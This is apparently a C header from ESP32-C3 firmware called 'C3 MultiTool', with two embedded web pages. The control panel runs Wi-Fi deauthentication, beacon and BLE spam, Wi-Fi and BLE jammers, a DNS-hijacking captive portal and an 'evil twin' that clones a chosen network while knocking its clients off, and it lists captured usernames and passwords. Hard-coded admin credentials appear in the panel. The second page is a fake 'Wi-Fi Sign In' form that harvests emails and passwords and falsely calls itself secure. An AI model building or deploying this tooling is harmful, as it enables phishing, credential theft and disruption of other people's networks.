#pragma once
#include <Arduino.h>

// ---------------------------------------------------------------------------
// Main control panel served at "/" (idle) and "/admin" (always).
// Stored in flash, served straight from PROGMEM-mapped flash.
// ---------------------------------------------------------------------------
static const char WEBUI_HTML[] PROGMEM = R"HTML(<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>C3 MultiTool</title>
<style>
:root{--bg:#0b1118;--card:#131c27;--card2:#0f1721;--line:#223143;--txt:#e6edf6;--dim:#8ea3b8;--acc:#2dd4bf;--acc2:#38bdf8;--warn:#f59e0b;--err:#f87171;--ok:#34d399}
*{box-sizing:border-box}
body{margin:0;background:radial-gradient(1200px 600px at 80% -10%,#12324a 0,var(--bg) 55%);color:var(--txt);font:14px/1.45 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
header{position:sticky;top:0;z-index:5;display:flex;flex-wrap:wrap;align-items:center;gap:8px;padding:10px 14px;background:rgba(11,17,24,.92);border-bottom:1px solid var(--line);backdrop-filter:blur(6px)}
h1{font-size:16px;margin:0 10px 0 0;letter-spacing:.5px;color:#fff}
h1 span{color:var(--acc)}
.chip{font-size:11px;padding:3px 8px;border:1px solid var(--line);border-radius:999px;background:var(--card2);color:var(--dim);white-space:nowrap}
.chip b{color:var(--txt);font-weight:600}
.chip.on{border-color:#1f6f68;color:var(--acc)}
.chip.hot{border-color:#7f4a12;color:var(--warn)}
main{max-width:1180px;margin:0 auto;padding:14px;display:grid;gap:14px;grid-template-columns:repeat(auto-fit,minmax(330px,1fr))}
.card{background:linear-gradient(180deg,var(--card) 0,var(--card2) 100%);border:1px solid var(--line);border-radius:12px;padding:14px;box-shadow:0 10px 30px rgba(0,0,0,.25)}
.card.wide{grid-column:1/-1}
.card h2{font-size:13px;margin:0 0 10px;text-transform:uppercase;letter-spacing:1px;color:var(--acc)}
.card p.note{color:var(--dim);font-size:12px;margin:6px 0 0}
label{display:block;font-size:11px;color:var(--dim);margin:8px 0 4px;text-transform:uppercase;letter-spacing:.6px}
input,select,textarea,button{font:inherit;color:var(--txt)}
input[type=text],input[type=password],input[type=number],select,textarea{width:100%;background:#0a121b;border:1px solid var(--line);border-radius:8px;padding:8px 9px;outline:none}
input:focus,select:focus,textarea:focus{border-color:var(--acc)}
textarea{min-height:76px;resize:vertical}
.row{display:flex;flex-wrap:wrap;gap:8px;align-items:flex-end}
.row>div{flex:1 1 110px}
button{cursor:pointer;background:#17293a;border:1px solid #2a4258;border-radius:8px;padding:8px 12px;transition:.15s;font-weight:600}
button:hover:not(:disabled){border-color:var(--acc);color:#fff;background:#1b344a}
button:disabled{opacity:.4;cursor:not-allowed}
button.primary{background:linear-gradient(135deg,#0f766e,#0e7490);border-color:#14b8a6;color:#fff}
button.danger{background:#3a1717;border-color:#7f2d2d;color:#fecaca}
button.ghost{background:transparent}
.btns{display:flex;flex-wrap:wrap;gap:8px;margin-top:10px}
table{width:100%;border-collapse:collapse;font-size:12px}
th,td{text-align:left;padding:6px 6px;border-bottom:1px solid #1b2836;vertical-align:middle}
th{color:var(--dim);font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.5px}
tbody tr{cursor:pointer}
tbody tr:hover{background:#162433}
tbody tr.sel{background:#12333a;box-shadow:inset 3px 0 0 var(--acc)}
.tbl{max-height:290px;overflow:auto;border:1px solid #1b2836;border-radius:8px;margin-top:8px}
.bar{height:8px;background:#0a121b;border:1px solid var(--line);border-radius:999px;overflow:hidden;margin-top:8px}
.bar i{display:block;height:100%;width:0;background:linear-gradient(90deg,var(--acc),var(--acc2));transition:width .2s}
.banner{display:none;max-width:1180px;margin:12px auto 0;padding:10px 14px;border:1px solid #7f4a12;background:#241708;border-radius:10px;color:#fcd34d;align-items:center;gap:10px;justify-content:space-between;flex-wrap:wrap}
.banner.show{display:flex}
#toast{position:fixed;left:50%;bottom:22px;transform:translateX(-50%) translateY(20px);background:#0f2a33;border:1px solid var(--acc);color:#d1fae5;padding:9px 14px;border-radius:10px;opacity:0;pointer-events:none;transition:.2s;z-index:20;max-width:92vw}
#toast.show{opacity:1;transform:translateX(-50%)}
#toast.bad{background:#3a1717;border-color:var(--err);color:#fecaca}
.mono-sm{font-size:11px;color:var(--dim)}
.pill{display:inline-block;padding:1px 6px;border-radius:6px;font-size:10px;border:1px solid var(--line);color:var(--dim)}
.cred-pass{color:var(--warn);word-break:break-all}
.ok{color:var(--ok)} .bad{color:var(--err)}
footer{max-width:1180px;margin:0 auto;padding:4px 14px 22px;color:var(--dim);font-size:11px}
a{color:var(--acc2)}
</style></head><body>
<header>
  <h1>C3 <span>MultiTool</span></h1>
  <span class="chip">mode <b id="mMode">...</b></span>
  <span class="chip">ip <b id="mIp">-</b></span>
  <span class="chip">heap <b id="mHeap">-</b></span>
  <span class="chip">up <b id="mUp">-</b></span>
  <span class="chip" id="mTx">tx <b>-</b></span>
  <span class="chip" id="mBle">ble <b>idle</b></span>
  <span class="chip" id="mSta">sta <b>off</b></span>
  <button class="danger ghost" id="btnReboot" style="margin-left:auto">Reboot</button>
</header>
<div class="banner" id="banner"><span id="bannerText"></span><button class="danger" id="bannerStop">STOP / RESTORE AP</button></div>
<main>
  <section class="card wide">
    <h2>Wi-Fi Scan</h2>
    <div class="btns" style="margin-top:0">
      <button class="primary" id="btnScan">Scan Networks</button>
      <span class="mono-sm" id="scanInfo" style="align-self:center">Not scanned yet</span>
    </div>
    <p class="note">A scan briefly changes the radio channel, so this page may disconnect for 2-4 seconds and then reconnect to the same AP. Results are kept.</p>
    <div class="tbl"><table>
      <thead><tr><th style="width:28px"></th><th>SSID</th><th>BSSID</th><th>CH</th><th>RSSI</th><th>Security</th></tr></thead>
      <tbody id="apBody"><tr><td colspan="6" class="mono-sm">No scan results yet.</td></tr></tbody>
    </table></div>
  </section>

  <section class="card">
    <h2>Deauth</h2>
    <div class="row">
      <div><label>Duration (s, 0 = until reset)</label><input type="number" id="deauthDur" min="0" max="3600" value="30"></div>
    </div>
    <div class="btns">
      <button class="primary" id="btnDeauth" disabled>Deauth Selected AP</button>
      <button id="btnDeauthAll">Deauth All</button>
    </div>
    <p class="note">Selected AP = radio row in the scan table. Single-AP deauth keeps the control AP on the target channel with the same configured SSID/password (reconnect to it to stop). Deauth All hops channels 1-13, so use a positive duration: the web UI is unreachable until the timer restores the AP.</p>
  </section>

  <section class="card">
    <h2>Beacon Spam</h2>
    <label>SSID list (one per line, empty = random SSIDs)</label>
    <textarea id="beaconSsids" placeholder="Free WiFi&#10;Hotel Guest&#10;CoffeeShop"></textarea>
    <div class="row"><div><label>Duration (s, 0 = until reset)</label><input type="number" id="beaconDur" min="0" max="3600" value="30"></div></div>
    <div class="btns"><button class="primary" id="btnBeacon">Start Beacon Spam</button></div>
    <p class="note">Spams randomised 802.11 beacons while hopping channels. Use a positive duration: the control AP hops with the attack and the web UI returns when the timer restores the AP. Duration 0 runs until serial stop or power-cycle.</p>
  </section>

  <section class="card">
    <h2>BLE Spam</h2>
    <div class="row">
      <div><label>Preset</label><select id="blePreset">
        <option value="all">All payloads</option>
        <option value="apple">Apple proximity / action</option>
        <option value="google">Google Fast Pair</option>
        <option value="samsung">Samsung watch</option>
        <option value="microsoft">Microsoft Swift Pair</option>
        <option value="flipper">Flipper-style</option>
      </select></div>
      <div><label>Duration (s, 0 = until Stop)</label><input type="number" id="bleDur" min="0" max="3600" value="60"></div>
    </div>
    <div class="btns">
      <button class="primary" id="btnBle">Start BLE Spam</button>
      <button class="danger" id="btnBleStop">Stop</button>
    </div>
    <p class="note" id="bleInfo">Idle. Wi-Fi + BLE share the same 2.4 GHz radio on the ESP32-C3; the softAP stays online while BLE advertises.</p>
  </section>

  <section class="card">
    <h2>Jammer</h2>
    <p class="mono-sm" id="jamInfo">Idle. Wi-Fi jammer floods deauth/disassociation and random beacons on one channel; BLE jammer floods non-connectable advertisements.</p>
    <div class="row">
      <div><label>Wi-Fi channel (1-13)</label><input type="number" id="jamWifiCh" min="1" max="13" value="1"></div>
      <div><label>Wi-Fi duration (s, 0 = until Stop)</label><input type="number" id="jamWifiDur" min="0" max="3600" value="30"></div>
    </div>
    <div class="btns"><button class="primary" id="btnJamWifi">Start Wi-Fi Jammer</button></div>
    <div class="row">
      <div><label>BLE duration (s, 0 = until Stop)</label><input type="number" id="jamBleDur" min="0" max="3600" value="60"></div>
    </div>
    <div class="btns">
      <button class="primary" id="btnJamBle">Start BLE Jammer</button>
      <button class="danger" id="btnJamStop" disabled>Stop Jammer</button>
    </div>
    <p class="note">Wi-Fi jammer: floods deauth/disassociation frames and random beacons on the chosen channel at 15 dBm while the control AP stays online on that channel with the same SSID/password. Reconnect to the control AP (same credentials) to stop it on another channel. BLE jammer: floods non-connectable BLE advertisements while the softAP stays online (shared radio). Timed runs restore the idle AP; 0 runs until Stop / power-cycle.</p>
  </section>

  <section class="card">
    <h2>Captive Portal</h2>
    <div class="row">
      <div><label>Portal SSID</label><input type="text" id="portalSsid" maxlength="32" value="Free WiFi"></div>
      <div><label>Channel</label><input type="number" id="portalCh" min="1" max="13" value="1"></div>
      <div><label>Duration (s, 0 = until Stop)</label><input type="number" id="portalDur" min="0" max="3600" value="0"></div>
    </div>
    <div class="btns"><button class="primary" id="btnPortal">Start Captive Portal</button></div>
    <p class="note">Open AP + DNS hijack + login page. The portal page is at <b>http://192.168.4.1/</b>; the control panel stays at <b>/admin</b> (Basic auth <b>admin / c3admin</b>).</p>
  </section>

  <section class="card">
    <h2>Evil Twin</h2>
    <label style="display:flex;align-items:center;gap:8px;text-transform:none;letter-spacing:0;font-size:12px;color:var(--txt)">
      <input type="checkbox" id="evilDeauth" checked style="width:auto"> Deauth clients from the real AP during the clone
    </label>
    <div class="row"><div><label>Duration (s, 0 = until Stop)</label><input type="number" id="evilDur" min="0" max="3600" value="0"></div></div>
    <div class="btns"><button class="primary" id="btnEvil" disabled>Start Evil Twin (selected AP)</button></div>
    <p class="note">Clones the selected SSID on the same channel as an open AP, with the captive portal. Admin panel: <b>/admin</b> (admin / c3admin). Select an AP in the scan table first.</p>
  </section>

  <section class="card wide">
    <h2>Captured Credentials</h2>
    <div class="btns" style="margin-top:0">
      <button id="btnCredsRefresh">Refresh</button>
      <button class="danger ghost" id="btnCredsClear">Clear</button>
    </div>
    <div class="tbl"><table>
      <thead><tr><th>Time</th><th>SSID</th><th>Username</th><th>Password</th><th>Client IP</th></tr></thead>
      <tbody id="credBody"><tr><td colspan="5" class="mono-sm">No credentials captured yet.</td></tr></tbody>
    </table></div>
  </section>

  <section class="card">
    <h2>OTA Firmware Update (Wi-Fi)</h2>
    <p class="mono-sm">Current firmware: <b id="fwVer">-</b>. Upload the app-only <b>.bin</b> (not the 4 MB merged image). The device flashes the inactive OTA slot and reboots.</p>
    <label>Firmware .bin</label>
    <input type="file" id="fwFile" accept=".bin,application/octet-stream">
    <div class="btns"><button class="primary" id="btnOta">Upload &amp; Flash</button></div>
    <div class="bar"><i id="otaBar"></i></div>
    <p class="note" id="otaMsg">Ready.</p>
  </section>

  <section class="card">
    <h2>Wi-Fi Repeater (NAT)</h2>
    <p class="mono-sm" id="repInfo">Not active. Shares an upstream Wi-Fi network through a local NAT AP.</p>
    <label>Upstream SSID</label>
    <input type="text" id="repUpSsid" maxlength="32" placeholder="Select an AP above or type a network name">
    <label>Upstream password</label>
    <input type="password" id="repUpPass" maxlength="64" placeholder="Leave empty for an open network">
    <div class="row">
      <div><label>Local AP SSID (optional)</label><input type="text" id="repApSsid" maxlength="32" placeholder="Same as upstream"></div>
      <div><label>Local AP password (optional)</label><input type="password" id="repApPass" maxlength="63" placeholder="Same as upstream"></div>
    </div>
    <div class="row"><div><label>Duration (s, 0 = until Stop)</label><input type="number" id="repDur" min="0" max="3600" value="0"></div></div>
    <div class="btns">
      <button class="primary" id="btnRepeater">Start Repeater</button>
      <button class="danger" id="btnRepStop">Stop Repeater</button>
    </div>
    <p class="note">Joins the upstream 2.4 GHz network and shares it via NAT; DHCP clients get the upstream DNS. Scan first and select an upstream AP in the table: the selected BSSID/channel is pinned so the STA cannot associate with the local softAP. If you type an SSID manually, it must match a scanned result (the strongest matching AP is used). By default the local AP reuses the upstream SSID and password (or stays open for an open upstream) and runs at <b>http://192.168.4.1/</b>; set a separate local SSID/password to keep a distinct AP name. If the local AP changes, reconnect to it to control or stop the repeater. Single radio: throughput is roughly halved.</p>
  </section>

  <section class="card">
    <h2>Home Wi-Fi (AP + STA)</h2>
    <p class="mono-sm" id="staInfo">Not linked. Linking keeps the control AP online and joins your router so OTA works from your LAN.</p>
    <label>Router SSID</label><input type="text" id="wifiSsid" maxlength="32">
    <label>Password</label><input type="password" id="wifiPass" maxlength="64">
    <div class="btns">
      <button id="btnWifi">Connect</button>
      <button class="ghost" id="btnUnlink">Unlink / back to AP only</button>
    </div>
  </section>

  <section class="card">
    <h2>Control AP Settings</h2>
    <p class="mono-sm" id="apInfo">Current AP: -</p>
    <label>Control AP SSID (1-32 characters)</label>
    <input type="text" id="apSsidIn" maxlength="32" placeholder="C3-MultiTool">
    <label>Control AP password (empty = open, 8-63 characters = WPA2)</label>
    <input type="password" id="apPassIn" maxlength="63" placeholder="Leave empty for an open AP">
    <div class="btns"><button class="primary" id="btnApSave">Save AP Settings</button></div>
    <p class="note">Stored in flash (NVS) and applied immediately while the control AP is in use (idle, attacks, home link); changing SSID/password disconnects current clients, so reconnect with the new credentials and open <b>http://192.168.4.1/</b>. The saved password is not shown again; leaving the field empty switches the control AP to an open network. Portal, evil twin and repeater keep their own local AP names/security while active, and the saved control credentials apply when they stop or fall back.</p>
  </section>
</main>
<footer>Standalone ESP32-C3 SuperMini firmware &middot; web UI, captive portal, OTA. <a href="https://github.com/encinnl2/esp32c3-multitool-webui" target="_blank" rel="noreferrer">source</a></footer>
<div id="toast"></div>
<script>
const $=id=>document.getElementById(id);
let st={},aps=[],sel=-1,timer=null,apsAt=0,scanWas=false,repBssid='';
function esc(s){return String(s==null?'':s).replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));}
function toast(msg,bad){const t=$('toast');t.textContent=msg;t.className='show'+(bad?' bad':'');clearTimeout(timer);timer=setTimeout(()=>{t.className='';},3200);}
async function getJSON(u){const r=await fetch(u,{cache:'no-store'});if(!r.ok)throw new Error('HTTP '+r.status);return r.json();}
async function post(u,data){const r=await fetch(u,{method:'POST',cache:'no-store',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:new URLSearchParams(data||{})});let j={};try{j=await r.json();}catch(e){}if(!r.ok||!j.ok)throw new Error(j.error||('HTTP '+r.status));return j;}
function fmtUp(s){s=Math.max(0,s|0);const h=(s/3600)|0,m=((s%3600)/60)|0,x=s%60;return (h?h+'h ':'')+m+'m '+x+'s';}
function modeLabel(m){return ({IDLE_AP:'IDLE / AP',DEAUTH:'DEAUTH',DEAUTH_ALL:'DEAUTH ALL',BEACON:'BEACON SPAM',PORTAL:'CAPTIVE PORTAL',EVIL_TWIN:'EVIL TWIN',BLE_SPAM:'BLE SPAM',REPEATER:'REPEATER',JAMMER_WIFI:'WIFI JAMMER',JAMMER_BLE:'BLE JAMMER'}[m]||m||'-');}
function renderStatus(){
  $('mMode').textContent=modeLabel(st.mode);
  $('mIp').textContent=(st.mode==='REPEATER'?st.ip:(st.staIp||st.ip))||'-';
  $('mHeap').textContent=Math.round((st.heap||0)/1024)+' KB';
  $('mUp').textContent=fmtUp(st.uptime||0);
  $('mTx').innerHTML='tx <b>'+(typeof st.txPower==='number'?st.txPower.toFixed(1):'-')+' dBm</b>';
  $('mBle').className='chip'+(st.ble?' hot':'');
  $('mBle').innerHTML='ble <b>'+(st.ble?(esc(st.bleMode||'on')):'idle')+'</b>';
  $('mSta').className='chip'+(st.staConnected?' on':'');
  $('mSta').innerHTML='sta <b>'+(st.staConnected?'linked':(st.staConnecting?'linking...':'off'))+'</b>';
  $('fwVer').textContent=st.fw||'-';
  const active=st.mode&&st.mode!=='IDLE_AP';
  let t='';
  if(active){
    t=modeLabel(st.mode)+' active';
    if(st.attackEndsIn>0)t+=' - '+st.attackEndsIn+'s left';
    else if(st.attackEndsIn<0)t+=' - running until Stop / reset';
    if(st.mode==='PORTAL'||st.mode==='EVIL_TWIN')t+=' - control panel: /admin (admin / c3admin)';
    if(st.mode==='REPEATER'){
      t+=' - local AP "'+(st.apSsid||'')+'" at http://'+st.ip+'/ - NAT '+(st.repeaterNapt?'on':'off');
      if(st.repeaterError)t+=' - '+st.repeaterError;
    }
  }
  if(st.ble)t+=(t?' | ':'')+'BLE spam running ('+(st.bleBursts||0)+' bursts)';
  if(st.jammerWifi)t+=(t?' | ':'')+'Wi-Fi jammer ch '+(st.jammerChannel||1)+' ('+(st.jammerFrames||0)+' frames)'+(st.jammerError?(' - '+st.jammerError):'');
  if(st.jammerBle)t+=(t?' | ':'')+'BLE jammer ('+(st.jammerBursts||0)+' bursts)'+(st.jammerError?(' - '+st.jammerError):'');
  $('banner').className='banner'+(t?' show':'');
  $('bannerText').textContent=t;
  const scanning=!!st.scanning;
  const idle=(st.mode==='IDLE_AP'||!st.mode)&&!scanning;
  $('scanInfo').textContent=scanning?'Scanning...':(st.scanDone?(st.scanCount+' networks'):'Not scanned yet');
  $('btnScan').disabled=scanning||!idle||st.ble;
  $('btnDeauth').disabled=!idle||st.ble||sel<0;
  $('btnDeauthAll').disabled=!idle||st.ble;
  $('btnBeacon').disabled=!idle||st.ble;
  $('btnBle').disabled=(st.mode&&st.mode!=='IDLE_AP')||st.ble||scanning;
  $('btnBleStop').disabled=!st.ble;
  $('btnPortal').disabled=!idle||st.ble;
  $('btnEvil').disabled=!idle||st.ble||sel<0;
  $('btnRepeater').disabled=!idle||st.ble;
  $('btnRepStop').disabled=st.mode!=='REPEATER';
  $('btnWifi').disabled=!idle||st.ble;
  $('btnJamWifi').disabled=!idle||st.ble;
  $('btnJamBle').disabled=!idle||st.ble;
  $('btnJamStop').disabled=!(st.jammerWifi||st.jammerBle);
  $('bleInfo').textContent=st.ble?('Active: '+(st.bleBursts||0)+' bursts'+(st.bleError?(' - '+st.bleError):'')):'Idle. Wi-Fi + BLE share the same 2.4 GHz radio on the ESP32-C3; the softAP stays online while BLE advertises.';
  if(st.jammerWifi||st.jammerBle){
    let s=st.jammerWifi?('Active: Wi-Fi jammer on channel '+(st.jammerChannel||1)+' - '+(st.jammerFrames||0)+' frames sent'):('Active: BLE jammer - '+(st.jammerBursts||0)+' bursts sent');
    if(st.jammerError)s+=' - '+st.jammerError;
    $('jamInfo').textContent=s;
  }else{
    $('jamInfo').textContent='Idle. Wi-Fi jammer floods deauth/disassociation and random beacons on one channel; BLE jammer floods non-connectable advertisements.';
  }
  const curAp=(st.apSsid||'-')+' ('+(st.apSecured?'WPA2':'OPEN')+')';
  const cfgAp=(st.ctrlSsid||'-')+' ('+(st.ctrlSecured?'WPA2':'OPEN')+')';
  $('apInfo').textContent='Current AP: '+curAp+' | saved control AP: '+cfgAp+(curAp!==cfgAp?' (applies when the control AP is active)':'');
  $('staInfo').textContent=st.staConnected?('Linked to "'+(st.staSsid||'')+'" at '+st.staIp):(st.staConnecting?'Connecting to "'+(st.staSsid||'')+'"...':'Not linked. Linking keeps the C3 AP online and joins your router so OTA works from your LAN.');
  if(st.mode==='REPEATER'){
    let s='Active: upstream "'+(st.staSsid||'')+'"';
    s+=st.staConnected?(' ('+st.staIp+')'):' (connecting)';
    s+=' -> local AP "'+(st.apSsid||'')+'" at '+st.ip;
    s+=' | NAT '+(st.repeaterNapt?'on':'off');
    if(st.repeaterDns)s+=' | DHCP DNS '+st.repeaterDns;
    s+=' | AP clients '+(st.apClients||0);
    if(st.repeaterError)s+=' | '+st.repeaterError;
    $('repInfo').textContent=s;
  }else if(st.staConnecting){
    $('repInfo').textContent='Connecting to upstream "'+(st.staSsid||'')+'"...';
  }else{
    $('repInfo').textContent='Not active. Shares an upstream Wi-Fi network through a local NAT AP.';
  }
}
function renderAps(){
  const b=$('apBody');
  if(sel>=aps.length)sel=-1;
  if(!aps.length){b.innerHTML='<tr><td colspan="6" class="mono-sm">No networks found.</td></tr>';return;}
  b.innerHTML=aps.map((a,i)=>'<tr data-i="'+i+'" class="'+(i===sel?'sel':'')+'"><td><input type="radio" name="ap" '+(i===sel?'checked':'')+'></td><td>'+esc(a.ssid||'(hidden)')+'</td><td>'+esc(a.bssid)+'</td><td>'+a.ch+'</td><td>'+a.rssi+'</td><td><span class="pill">'+esc(a.enc)+'</span></td></tr>').join('');
  b.querySelectorAll('tr').forEach(tr=>tr.onclick=()=>{sel=parseInt(tr.dataset.i,10);renderAps();renderStatus();const a=aps[sel];if(a&&a.ssid){$('repUpSsid').value=a.ssid;repBssid=a.bssid||'';}});
}
function renderCreds(list){
  const b=$('credBody');
  if(!list||!list.length){b.innerHTML='<tr><td colspan="5" class="mono-sm">No credentials captured yet.</td></tr>';return;}
  b.innerHTML=list.map(c=>'<tr><td>'+esc(c.t)+'</td><td>'+esc(c.s)+'</td><td>'+esc(c.u)+'</td><td class="cred-pass">'+esc(c.p)+'</td><td>'+esc(c.ip)+'</td></tr>').join('');
}
async function refreshCreds(){try{const j=await getJSON('/api/creds');renderCreds(j.creds);}catch(e){}}
async function refreshAps(){try{const j=await getJSON('/api/aps');aps=j.aps||[];renderAps();}catch(e){}}
async function action(fn,msg){try{await fn();toast(msg);}catch(e){toast('Error: '+e.message,true);}}
$('btnScan').onclick=()=>{action(()=>post('/api/scan',{}),'Scan scheduled - page may disconnect briefly');};
$('btnDeauth').onclick=()=>{if(sel<0)return toast('Select an AP in the scan table first',true);const d=$('deauthDur').value;action(()=>post('/api/deauth',{idx:sel,duration:d}),'Deauth scheduled for AP #'+sel);};
$('btnDeauthAll').onclick=()=>{const d=$('deauthDur').value;action(()=>post('/api/deauthall',{duration:d}),'Deauth-all scheduled');};
$('btnBeacon').onclick=()=>{action(()=>post('/api/beacon',{duration:$('beaconDur').value,ssids:$('beaconSsids').value}),'Beacon spam scheduled');};
$('btnBle').onclick=()=>{action(()=>post('/api/ble',{preset:$('blePreset').value,duration:$('bleDur').value}),'BLE spam starting');};
$('btnBleStop').onclick=()=>{action(()=>post('/api/stop',{}),'Stopping BLE spam');};
$('btnPortal').onclick=()=>{action(()=>post('/api/portal',{ssid:$('portalSsid').value,ch:$('portalCh').value,duration:$('portalDur').value}),'Portal starting - reconnect to the portal SSID and open /admin');};
$('btnEvil').onclick=()=>{if(sel<0)return toast('Select an AP in the scan table first',true);action(()=>post('/api/evil',{idx:sel,deauth:$('evilDeauth').checked?1:0,duration:$('evilDur').value}),'Evil twin starting - reconnect to the cloned SSID and open /admin');};
$('btnCredsRefresh').onclick=refreshCreds;
$('btnCredsClear').onclick=()=>{action(()=>post('/api/creds/clear',{}).then(refreshCreds),'Credentials cleared');};
$('btnReboot').onclick=()=>{action(()=>post('/api/reboot',{}),'Rebooting...');};
$('bannerStop').onclick=()=>{action(()=>post('/api/stop',{}),'Stopping and restoring AP');};
$('btnWifi').onclick=()=>{const ssid=$('wifiSsid').value.trim();if(!ssid)return toast('Enter a router SSID',true);action(()=>post('/api/wifi',{ssid:ssid,pass:$('wifiPass').value}),'Connecting to router (AP stays online)');};
$('btnUnlink').onclick=()=>{action(()=>post('/api/unlink',{}),'Unlinking and restoring AP');};
$('repUpSsid').addEventListener('input',()=>{repBssid='';});
$('btnRepeater').onclick=()=>{
  const ssid=$('repUpSsid').value.trim();
  if(!ssid)return toast('Enter or select an upstream SSID',true);
  const p=$('repUpPass').value;
  if(p.length&&p.length<8)return toast('Upstream password must be empty or at least 8 characters',true);
  const ap=$('repApPass').value;
  if(ap.length&&ap.length<8)return toast('Local AP password must be empty or at least 8 characters',true);
  action(()=>post('/api/repeater',{ssid:ssid,pass:p,apssid:$('repApSsid').value.trim(),appass:ap,duration:$('repDur').value,bssid:repBssid}),'Repeater starting - reconnect to the local AP if its SSID/password changes');
};
$('btnRepStop').onclick=()=>{action(()=>post('/api/stop',{}),'Stopping repeater and restoring AP');};
$('btnApSave').onclick=()=>{
  const ssid=$('apSsidIn').value.trim();
  const pass=$('apPassIn').value;
  if(!ssid)return toast('Enter a control AP SSID',true);
  if(ssid.length>32)return toast('SSID must be 32 characters or fewer',true);
  if(pass.length&&pass.length<8)return toast('Password must be empty (open) or at least 8 characters',true);
  if(pass.length>63)return toast('Password must be 63 characters or fewer',true);
  action(async()=>{await post('/api/apsettings',{ssid:ssid,pass:pass});$('apSsidIn').value='';$('apPassIn').value='';},'AP settings saved - control AP will use the new SSID/password');
};
$('btnJamWifi').onclick=()=>{
  const ch=parseInt($('jamWifiCh').value,10);
  if(!(ch>=1&&ch<=13))return toast('Channel must be 1-13',true);
  action(()=>post('/api/jammer/wifi',{ch:ch,duration:$('jamWifiDur').value}),'Wi-Fi jammer starting on channel '+ch+' - reconnect to the control AP on that channel to stop');
};
$('btnJamBle').onclick=()=>{action(()=>post('/api/jammer/ble',{duration:$('jamBleDur').value}),'BLE jammer starting');};
$('btnJamStop').onclick=()=>{action(()=>post('/api/stop',{}),'Stopping jammer and restoring AP');};
$('btnOta').onclick=()=>{
  const f=$('fwFile').files[0];
  if(!f)return toast('Choose a firmware .bin file first',true);
  if(!/\.bin$/i.test(f.name))return toast('File must be a .bin',true);
  const xhr=new XMLHttpRequest();
  $('otaBar').style.width='0%';$('otaMsg').textContent='Uploading '+f.name+' ('+Math.round(f.size/1024)+' KB)...';$('btnOta').disabled=true;
  xhr.open('POST','/update');
  xhr.upload.onprogress=e=>{if(e.lengthComputable)$('otaBar').style.width=Math.round(e.loaded/e.total*100)+'%';};
  xhr.onload=()=>{
    $('btnOta').disabled=false;
    let j={};try{j=JSON.parse(xhr.responseText);}catch(e){}
    if(xhr.status===200&&j.ok){$('otaBar').style.width='100%';$('otaMsg').textContent='Update OK - device rebooting. Reconnect and reload this page.';toast('Firmware updated, rebooting');}
    else{$('otaMsg').textContent='Update failed: '+(j.error||('HTTP '+xhr.status));toast('OTA update failed',true);}
  };
  xhr.onerror=()=>{$('btnOta').disabled=false;$('otaMsg').textContent='Upload error (connection lost).';toast('OTA upload error',true);};
  const fd=new FormData();fd.append('firmware',f);xhr.send(fd);
};
async function poll(){
  try{
    st=await getJSON('/api/status');
    renderStatus();
    if(scanWas&&!st.scanning)apsAt=0;
    scanWas=!!st.scanning;
    if(Date.now()-apsAt>2500&&!st.scanning){apsAt=Date.now();await refreshAps();}
    if(st.mode==='PORTAL'||st.mode==='EVIL_TWIN'||st.creds>0)await refreshCreds();
  }catch(e){$('mMode').textContent='reconnecting...';}
  setTimeout(poll,1500);
}
refreshAps();poll();
</script></body></html>)HTML";

// ---------------------------------------------------------------------------
// Captive portal login page. __SSID__ and __ERROR__ are substituted at runtime.
// ---------------------------------------------------------------------------
static const char PORTAL_HTML[] PROGMEM = R"HTML(<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Wi-Fi Login</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:18px;background:linear-gradient(160deg,#0f2740 0,#07121d 60%,#0b1f2f 100%);color:#e8f1fb;font:15px/1.5 system-ui,-apple-system,Segoe UI,Roboto,Arial,sans-serif}
.card{width:100%;max-width:390px;background:rgba(14,25,38,.94);border:1px solid #25415a;border-radius:16px;padding:26px 24px;box-shadow:0 24px 60px rgba(0,0,0,.45)}
.logo{width:46px;height:46px;border-radius:12px;background:linear-gradient(135deg,#14b8a6,#0ea5e9);display:flex;align-items:center;justify-content:center;font-weight:800;font-size:20px;margin-bottom:14px}
h1{margin:0 0 6px;font-size:21px;font-weight:700}
.sub{margin:0 0 18px;color:#9fb4c9;font-size:13.5px}
.sub b{color:#e8f1fb;word-break:break-word}
label{display:block;font-size:12px;color:#a8bdd2;margin:12px 0 5px;font-weight:600}
input{width:100%;padding:11px 12px;border-radius:9px;border:1px solid #2b4763;background:#09121c;color:#e8f1fb;font:inherit;outline:none}
input:focus{border-color:#2dd4bf;box-shadow:0 0 0 3px rgba(45,212,191,.14)}
button{width:100%;margin-top:18px;padding:12px;border:0;border-radius:9px;background:linear-gradient(135deg,#0d9488,#0284c7);color:#fff;font:700 15px/1 system-ui,sans-serif;cursor:pointer}
button:active{transform:translateY(1px)}
.err{margin:0 0 12px;padding:9px 11px;border:1px solid #7f2d2d;background:#3a1717;color:#fecaca;border-radius:8px;font-size:13px}
.foot{margin:18px 0 0;color:#7f97ad;font-size:11.5px;text-align:center;line-height:1.5}
.secure{display:flex;gap:6px;align-items:center;color:#7f97ad;font-size:11.5px;margin-top:14px;justify-content:center}
</style></head><body>
<div class="card">
  <div class="logo">W</div>
  <h1>Wi-Fi Sign In</h1>
  <p class="sub">Sign in to connect to <b>__SSID__</b> and get internet access.</p>
  __ERROR__
  <form method="POST" action="/capture" autocomplete="off">
    <label for="email">Email or phone number</label>
    <input id="email" name="email" type="text" inputmode="email" placeholder="name@example.com" required autofocus>
    <label for="password">Password</label>
    <input id="password" name="password" type="password" placeholder="Network password" required>
    <button type="submit">Connect</button>
  </form>
  <div class="secure">Secure guest network access</div>
  <p class="foot">By continuing you agree to the network Terms of Service and Privacy Policy.</p>
</div>
</body></html>)HTML";
